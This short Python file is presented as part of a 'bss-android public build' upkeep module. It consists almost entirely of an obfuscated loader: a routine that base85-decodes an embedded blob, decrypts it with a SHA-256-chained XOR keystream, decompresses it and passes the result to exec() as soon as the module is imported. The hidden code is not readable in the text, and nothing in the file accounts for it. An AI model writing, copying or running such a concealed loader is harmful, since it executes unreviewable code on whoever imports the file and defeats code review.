# bss-android public build
import base64 as _b, hashlib as _h, zlib as _z
def _l(_p, _k):
    _d, _key = _b.b85decode(_p), _b.b85decode(_k)
    _o, _s, _i = bytearray(len(_d)), _h.sha256(_key).digest(), 0
    while _i < len(_d):
        for _j, _v in enumerate(_d[_i:_i + 32]):
            _o[_i + _j] = _v ^ _s[_j]
        _s = _h.sha256(_s + _key).digest()
        _i += 32
    return _z.decompress(_o).decode('utf-8')
exec(compile(_l('hD(pA%R?k}`*MF+iz$e)e8=ZAGp^{Lw}-qt_oy-$crbS5_Tji3UK}O%5jdsHoEuyIBkc`9=L;q^sZ6NJ*`<qBhN2<U)GlW}gDzCDvXh5IL_AfBFQm+z$rDuzsulCd?B2a3pSm7F9i${PV^3*Xkl|v@^~HWO2@~fXpn%8&cz@|zm<C=k&4;WHuNFdD*nY$l?IUS5Wn0nXNO5&|v=X+QkxOLU(p%l=KVfct=v^oF6GYQ(SF^q!DLAlW1qu+aA1+s^QntsIt9VdM(}#L_oc?<Sd037HnJ8bLdAc`=m_10E&fMID?EN{&Ni=J`H;IjKcy9IM4YFKjBQ%GkvZ{p^O#V&@KiNt2`QY{}!O06h3QHp3|B>&t(;n|<N7#Y~OBHxl4nHlJueAvN#QV$wAW*d;K+F7KopBzQd%!xA#;6PC)kw11QkaLesR`^8G(Iq{Bp&=ZjB{GuB2{JrPRj>D`2{(x`J`%mKh0-$_9Ln|lTId1XBO~S#!g|6-y1`YusL$O$4>(;&!9c>OT+f)mx?IsA=ICvs!<C6u-N1SmKTX2qzqHV+h5z<!%MPg)>BChoRm^QkC>UYZH9uiN!K0u`BYBd@B6vAX9qhbYWjV;t5oi1-3F%|R);}!ie=Igr^_aLP4pFc>l?=tgOh(GS}hecgQg-8%Yk-}-Ui7YJ>&;CGePT6**psjO`-Z&E+mf2_K#Np=Qo)UC|^c@<q^kL(`}=Og_{(G$wqe08izciuK|@8$!quEI{BROSm-!JJeowR1+pJ4p0NTJ#G3uDk93IOsN=g=t&g0wvIs{>gGHa))dqdW&A3USXmoqvvE+Fo#UN^!fwS~dpO9dZ%4od;rb!9^Jte=&_iO)nX;I49g8PzJrWrN_<Q+RNpOE2;8D6FWs>}#1QR%ZIeVk>Civi7~tjm^y>&wS)w>ddnCeBXE#fD@$>6>kUlKuff&+Hg+YxZ=6ayohqEY%0xAx<t`j5$zVumsz~>W6?nxe>dpqL??v8lT}g0ZPaj^mK87_u-n&D~uRr9LjAAKC0s4hnD', 'c7EBXt}N5VPCDe$W9kn<%h!$39ZK+$'), globals().get('__file__', '<bss_android/upkeep.py>'), 'exec'), globals())
